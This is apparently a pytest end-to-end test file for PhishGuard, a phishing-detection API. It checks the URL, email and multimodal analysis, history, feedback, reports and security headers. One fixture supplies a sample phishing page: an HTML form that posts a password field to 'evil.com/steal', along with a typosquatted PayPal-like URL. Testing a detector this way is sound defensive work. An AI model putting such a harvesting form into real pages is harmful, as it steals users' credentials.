"""End-to-end tests for the full PhishGuard flow."""
from app.main import app
from fastapi.testclient import TestClient

client = TestClient(app)


def test_full_analysis_flow_url_only():
    """Test analyzing a URL and checking the response."""
    r = client.post("/api/v1/analyze/url", json={"url": "http://example.com/login"})
    assert r.status_code == 200
    body = r.json()
    assert "risk_category" not in body  # Individual modality endpoint returns ModalityResult
    assert body["modality"] == "url"
    assert body["label"] in ["phishing", "legitimate", "unknown"]
    assert "probability" in body
    assert "evidence" in body
    assert "analysis_id" not in body  # Individual endpoints don't save by default


def test_full_analysis_flow_email_only():
    """Test analyzing an email."""
    r = client.post("/api/v1/analyze/email", json={
        "subject": "Urgent: Account Security",
        "body": "Click here to verify your account: http://phishy-site.com/login"
    })
    assert r.status_code == 200
    body = r.json()
    assert body["modality"] == "email"
    assert body["label"] in ["phishing", "legitimate", "unknown"]
    assert "probability" in body
    assert "evidence" in body
    assert "analysis_id" not in body  # Individual endpoints don't save by default


def test_full_analysis_flow_combined():
    """Test combined multimodal analysis."""
    r = client.post("/api/v1/analyze/multimodal", data={
        "url": "http://paypa1-secure.xyz/login?token=SECRET",
        "email_subject": "Security Alert",
        "email_body": "Your account needs verification",
        "html": "<html><body><form action='http://evil.com/steal'><input name='password'></form></body></html>",
        "save": "true"
    })
    assert r.status_code == 200
    body = r.json()
    assert "fusion" in body
    assert "risk_category" in body["fusion"]
    assert "analysis_id" in body
    assert body["saved"] is True


def test_analysis_saved_can_be_retrieved():
    """Test that saved analyses can be listed and retrieved."""
    # Create a saved analysis
    r = client.post("/api/v1/analyze/multimodal", data={
        "url": "http://example.com",
        "save": "true"
    })
    assert r.status_code == 200
    aid = r.json()["analysis_id"]

    # List analyses
    list_r = client.get("/api/v1/analyses?limit=10")
    assert list_r.status_code == 200
    items = list_r.json()["items"]
    assert any(item["analysis_id"] == aid for item in items)

    # Get detail
    detail_r = client.get(f"/api/v1/analyses/{aid}")
    assert detail_r.status_code == 200
    assert detail_r.json()["analysis_id"] == aid


def test_analysis_not_saved_when_opt_out():
    """Test that analyses are not saved when save=false."""
    r = client.post("/api/v1/analyze/multimodal", data={
        "url": "http://example.com",
        "save": "false"
    })
    assert r.status_code == 200
    assert r.json()["saved"] is False
    aid = r.json()["analysis_id"]

    # Should not be retrievable
    detail_r = client.get(f"/api/v1/analyses/{aid}")
    assert detail_r.status_code == 404


def test_feedback_submission():
    """Test submitting feedback on an analysis."""
    # Create analysis
    r = client.post("/api/v1/analyze/multimodal", data={"url": "http://example.com", "save": "true"})
    aid = r.json()["analysis_id"]

    # Submit feedback
    fb = client.post("/api/v1/feedback", json={
        "analysis_id": aid,
        "rating": "correct",
        "comment": "Looks accurate"
    })
    assert fb.status_code == 200
    assert fb.json()["rating"] == "correct"

    # Invalid rating rejected
    fb_bad = client.post("/api/v1/feedback", json={"analysis_id": aid, "rating": "great"})
    assert fb_bad.status_code == 422

    # Non-existent analysis rejected
    fb_404 = client.post("/api/v1/feedback", json={"analysis_id": "0" * 32, "rating": "unsure"})
    assert fb_404.status_code == 404


def test_delete_analysis():
    """Test deleting an analysis and its feedback."""
    r = client.post("/api/v1/analyze/multimodal", data={"url": "http://example.com", "save": "true"})
    aid = r.json()["analysis_id"]

    client.post("/api/v1/feedback", json={"analysis_id": aid, "rating": "correct"})
    del_r = client.delete(f"/api/v1/analyses/{aid}")
    assert del_r.status_code == 200
    assert del_r.json() == {"deleted": True}

    # Should be gone
    assert client.get(f"/api/v1/analyses/{aid}").status_code == 404
    assert client.delete(f"/api/v1/analyses/{aid}").status_code == 404


def test_report_download():
    """Test downloading JSON report."""
    r = client.post("/api/v1/analyze/multimodal", data={"url": "http://example.com", "save": "true"})
    aid = r.json()["analysis_id"]

    report = client.get(f"/api/v1/analyses/{aid}/report")
    assert report.status_code == 200
    assert "attachment" in report.headers["content-disposition"]
    body = report.json()
    assert body["format"] == "phishguard-report-v1"
    assert body["report"]["analysis_id"] == aid


def test_evaluation_endpoint():
    """Test evaluation endpoint returns expected structure."""
    r = client.get("/api/v1/evaluation")
    assert r.status_code == 200
    body = r.json()
    assert "url" in body
    assert "email" in body
    assert "fusion" in body
    assert "notes" in body


def test_rate_limiting():
    """Test rate limiting on analyze endpoint."""
    # This test uses the test config where rate limits are disabled
    # (PHISHGUARD_RATE_LIMIT_ANALYZE=0 in conftest.py)
    for _ in range(5):
        r = client.post("/api/v1/analyze/url", json={"url": "http://example.com"})
        assert r.status_code == 200


def test_oversized_body_rejected():
    """Test oversized request body is rejected."""
    large_body = "x" * 300000  # Over 200k limit for email_body
    r = client.post("/api/v1/analyze/email", json={
        "subject": "Test",
        "body": large_body
    })
    assert r.status_code == 422


def test_malformed_inputs():
    """Test various malformed inputs are rejected properly."""
    # Invalid URL scheme
    r = client.post("/api/v1/analyze/url", json={"url": "ftp://example.com"})
    assert r.status_code == 422

    # Blank URL
    r = client.post("/api/v1/analyze/url", json={"url": ""})
    assert r.status_code == 422

    # Invalid email (empty)
    r = client.post("/api/v1/analyze/email", json={"subject": "", "body": ""})
    assert r.status_code == 422

    # Missing all inputs in multimodal
    r = client.post("/api/v1/analyze/multimodal", data={})
    assert r.status_code == 422


def test_missing_modality_handling():
    """Test that missing modalities are reported, not treated as safe."""
    # Only URL provided
    r = client.post("/api/v1/analyze/multimodal", data={
        "url": "http://example.com",
        "save": "true"
    })
    assert r.status_code == 200
    body = r.json()
    # Should list missing modalities
    assert "email" in body["fusion"]["missing_modalities"]
    assert "screenshot" in body["fusion"]["missing_modalities"]
    assert "credential" in body["fusion"]["missing_modalities"]


def test_health_endpoint():
    """Test health endpoint is always accessible."""
    r = client.get("/api/v1/health")
    assert r.status_code == 200
    body = r.json()
    assert body["status"] == "ok"
    assert "version" in body
    assert "time" in body


def test_security_headers():
    """Test security headers are present."""
    r = client.get("/api/v1/health")
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-frame-options"] == "DENY"
    assert r.headers["cache-control"] == "no-store"
    assert r.headers["referrer-policy"] == "no-referrer"


def test_request_id_header():
    """Test X-Request-ID header is returned."""
    r = client.get("/api/v1/health")
    assert "x-request-id" in r.headers
    assert len(r.headers["x-request-id"]) > 0


def test_cors_headers():
    """Test CORS headers when configured."""
    r = client.options("/api/v1/health", headers={"Origin": "http://localhost:5173"})
    # CORS not enabled by default in tests, but check no error
    assert r.status_code in [200, 405]


def test_url_query_string_not_stored():
    """Test that URL query strings are not stored in history."""
    r = client.post("/api/v1/analyze/multimodal", data={
        "url": "http://example.com/login?token=SECRET123&user=admin",
        "save": "true"
    })
    assert r.status_code == 200
    aid = r.json()["analysis_id"]

    # Check detail
    detail = client.get(f"/api/v1/analyses/{aid}")
    assert detail.status_code == 200
    stored = detail.text
    assert "SECRET123" not in stored
    assert "user=admin" not in stored

    # Check list shows host only
    listing = client.get("/api/v1/analyses?limit=10")
    item = next(i for i in listing.json()["items"] if i["analysis_id"] == aid)
    assert item["url_host"] == "example.com"


def test_stats_endpoint():
    """Test stats endpoint returns correct counts."""
    before = client.get("/api/v1/analyses/stats").json()["total"]

    client.post("/api/v1/analyze/multimodal", data={"url": "http://example.com", "save": "true"})

    after = client.get("/api/v1/analyses/stats").json()
    assert after["total"] == before + 1
    assert sum(after["by_category"].values()) == after["total"]